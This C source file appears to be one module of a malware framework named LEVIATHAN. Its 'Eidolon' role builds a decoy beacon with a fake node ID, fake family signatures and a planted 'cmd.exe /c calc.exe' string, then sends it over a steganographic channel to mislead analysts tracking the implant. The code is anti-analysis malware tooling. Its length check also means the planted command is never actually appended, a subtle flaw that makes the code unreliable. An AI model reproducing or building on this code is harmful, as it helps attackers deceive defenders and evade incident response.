/*
 * LEVIATHAN — EIDOLON (Tier 13, Special)
 * Deniable honeypot identity. Emits a second-class broadcast via stego
 * that impersonates a different malware family — different broadcast
 * voice, fake metadata, an obviously vulnerable handoff — so an analyst
 * pivoting toward us by signature walks into our honeypot channel first
 * and wastes their cycle budget on decoy traffic.
 *
 * The Eidolon channel has its own fake node_id (our real one XOR a
 * fixed canary) and a planted "cmd.exe /c calc.exe" tail.
 */

#include "../include/roles.h"

static u32 g_eidolon_fake_id;

void lv_role_eidolon(void) {
    if (!g_eidolon_fake_id) {
        g_eidolon_fake_id = g_state.node_id ^ 0xDEADBEEF;
    }

    u8 fake_beacon[32];
    u32 p = 0;
    *(u32 *)(fake_beacon + p) = 0xB1B2A5A5;       /* decoy "evil" sig */
    p += 4;
    *(u32 *)(fake_beacon + p) = g_eidolon_fake_id;
    p += 4;
    *(u32 *)(fake_beacon + p) = 0x434F434B;       /* fake "cocky" proto-tag */
    p += 4;
    *(u64 *)(fake_beacon + p) = GetTickCount64();
    p += 8;

    const u8 *tail = (const u8 *)"cmd.exe /c calc.exe";
    u32 tlen = 19;
    if (p + tlen < sizeof(fake_beacon)) {
        memcpy(fake_beacon + p, tail, tlen);
        p += tlen;
    }

    int chan = (int)((GetTickCount64() / 60000) % 7);
    lv_stego_send(fake_beacon, p, chan);
}
